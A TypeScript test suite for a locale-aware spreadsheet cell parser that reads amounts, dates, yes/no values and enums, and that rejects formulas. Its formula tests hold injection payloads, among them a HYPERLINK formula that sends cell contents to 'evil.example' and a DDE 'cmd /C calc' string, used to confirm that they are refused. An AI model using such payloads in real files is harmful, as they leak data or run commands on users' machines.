/** What a cell says: amounts, days, yes and no, in the ways in which countries and programs write them. */
import { describe, expect, test } from 'bun:test'
import type { DataSchema } from '../../../schema/data.ts'
import { guessWriting } from '../../index.ts'
import { plainDay, plainNumber, readCell } from '../read-cell.ts'

const DE = { decimal: ',', days: 'dmy' } as const
const US = { decimal: '.', days: 'mdy' } as const
const AMOUNT: DataSchema = { type: 'string', format: 'decimal', currency: 'EUR' }
const value = (cell: Parameters<typeof readCell>[0], schema: DataSchema, writing: Parameters<typeof readCell>[2] = DE) => {
  const read = readCell(cell, schema, writing)
  return 'value' in read ? read.value : `${read.code}: ${read.message}`
}

describe('amounts', () => {
  test.each([
    ['1.234,56', '1234.56'], ['1234,5', '1234.5'], ['0,05', '0.05'], ['1.234', '1234'], ['1.234.567,00', '1234567.00'], ["1'234,50", '1234.50'], ['1 234,50', '1234.50'], ['1\u202f234,50', '1234.50'], ['-12,00', '-12.00'],
    ['12,00-', '-12.00'], ['(12,00)', '-12.00'], ['−7', '-7'], ['+7', '7'], ['007', '7'], ['12.34', null], ['1.23,4', null], ['1.234.56', null], ["1.234'567", null], ['1,234,567', null], ['12,', null], ['', null], ['(-5)', null], ['1e5', null], ['12 a', null],
  ])('%s with a comma', (text, expected) => expect(plainNumber(text, DE)).toBe(expected))
  test.each([['1,234.56', '1234.56'], ['1234.5', '1234.5'], ['1.234', '1.234'], ['1,234', '1234'], ['1.234,56', null], ['12,34', null]])('%s with a dot', (text, expected) => expect(plainNumber(text, US)).toBe(expected))

  test('with a currency: the one of the field, none, and another one', () => {
    for (const text of ['1.234,56 €', '€ 1.234,56', 'EUR 1.234,56', '1.234,56 EUR', '$ 1.234,56', ' 1.234,56 ']) expect(value(text, AMOUNT)).toBe('1234.56')
    expect(value('-€5,00', AMOUNT)).toBe('-5.00')
    expect(value('CHF 12,00', AMOUNT)).toBe('not_readable: "CHF 12,00" is in CHF, and this field is in EUR.')
    expect(value('12,00 £', AMOUNT)).toBe('not_readable: "12,00 £" is in GBP, and this field is in EUR.')
    expect(value('viel', AMOUNT)).toBe('not_readable: "viel" is no amount in the form 1.234,56.')
  })

  test('a number of a JSON file, and one whose digits are lost', () => {
    expect([value(120.5, AMOUNT), value(7, AMOUNT)]).toEqual(['120.5', '7'])
    expect(value(12345678901234567890, AMOUNT)).toStartWith('not_readable: This number is too long')
    expect(value(1e-9, AMOUNT)).toStartWith('not_readable: 1e-9 is no amount')
  })
})

describe('days', () => {
  test.each([['31.12.2026', '2026-12-31'], ['1.2.2026', '2026-02-01'], ['01/02/26', '2026-02-01'], ['2026-02-01', '2026-02-01'], ['01.02.2026 14:30', '2026-02-01'], ['29.02.2027', null], ['12.31.2026', null], ['2026', null], ['1.2', null], ['01.02.026', null]])('%s, the day first', (text, expected) => expect(plainDay(text, DE)).toBe(expected))
  test.each([['12/31/2026', '2026-12-31'], ['2/1/2026', '2026-02-01'], ['31/12/2026', null]])('%s, the month first', (text, expected) => expect(plainDay(text, US)).toBe(expected))
  test('a moment, with a zone and without one', () => {
    const MOMENT: DataSchema = { type: 'string', format: 'date-time' }
    expect([value('01.02.2026 9:05', MOMENT), value('2026-02-01T09:05:07+0100', MOMENT), value('01.02.2026 25:00', MOMENT)]).toEqual(['2026-02-01T09:05:00Z', '2026-02-01T09:05:07+01:00', 'not_readable: "01.02.2026 25:00" is no moment in the form 31.12.2026 14:30.'])
  })
})

test('yes and no, whole numbers, one of a few words, and an empty cell', () => {
  const YES: DataSchema = { type: 'boolean' }
  expect(['Ja', 'nein', 'TRUE', '0', 'x', 1].map((cell) => value(cell, YES))).toEqual([true, false, true, false, true, true])
  expect(value('vielleicht', YES)).toBe('not_readable: "vielleicht" is neither yes nor no.')
  expect([value('1.200', { type: 'integer' }), value('12,0', { type: 'integer' }), value('12,5', { type: 'integer' })]).toEqual([1200, 12, 'not_readable: "12,5" is no whole number.'])
  const STATUS: DataSchema = { type: 'string', enum: ['open', 'paid'] }
  expect([value(' Paid ', STATUS), value('bezahlt', STATUS)]).toEqual(['paid', 'not_readable: "bezahlt" is none of: open, paid. Say what it means.'])
  expect([value('  ', STATUS), value(null, YES), value(undefined, YES)]).toEqual([undefined, undefined, undefined])
  expect(value('  two blanks stay  ', { type: 'string' })).toBe('  two blanks stay')
})

describe('formulas are never worked out, and never kept as a value', () => {
  const TEXT: DataSchema = { type: 'string' }
  test.each(['=A1*2', ' =SUM(B2:B9)', '=HYPERLINK("https://evil.example/?x="&A1,"open")', '@SUM(1)', "+cmd|' /C calc'!A0", '-SUM(A1)'])('%s', (cell) => {
    for (const schema of [TEXT, AMOUNT]) expect(value(cell, schema)).toBe('formula: This cell holds a formula and not its value. Save the table with its values.')
  })
  test.each(['#N/A', '#NV', '#REF!', '#DIV/0!', '#WERT!'])('%s', (cell) => expect(value(cell, TEXT)).toBe(`formula: This cell holds ${cell}, an error of a spreadsheet.`))
  test('what only looks like one', () => {
    for (const cell of ['+49 170 1234567', '- the lamp is broken', '@mia please look', '-12', '#4711', 'a = b']) expect(value(cell, TEXT)).toBe(cell)
    expect(value('="00123"', TEXT)).toBe('00123')
  })
})

test('how a file writes numbers and days is proposed, and it says when no value tells', () => {
  expect(guessWriting(['1.234,56', '7,00', '31.12.2026', 'text'])).toEqual({ decimal: ',', days: 'dmy', isSure: { decimal: true, days: true } })
  expect(guessWriting(['1,234.56', '12/31/2026'])).toEqual({ decimal: '.', days: 'mdy', isSure: { decimal: true, days: true } })
  expect(guessWriting(['1.234', '03/04/2026'])).toEqual({ decimal: '.', days: 'ymd', isSure: { decimal: false, days: false } })
  expect(guessWriting(['7,50', '7.50']).isSure.decimal).toBe(false)
  expect(guessWriting([12, null, undefined, '2026-01-02'])).toMatchObject({ days: 'ymd', isSure: { days: true } })
})
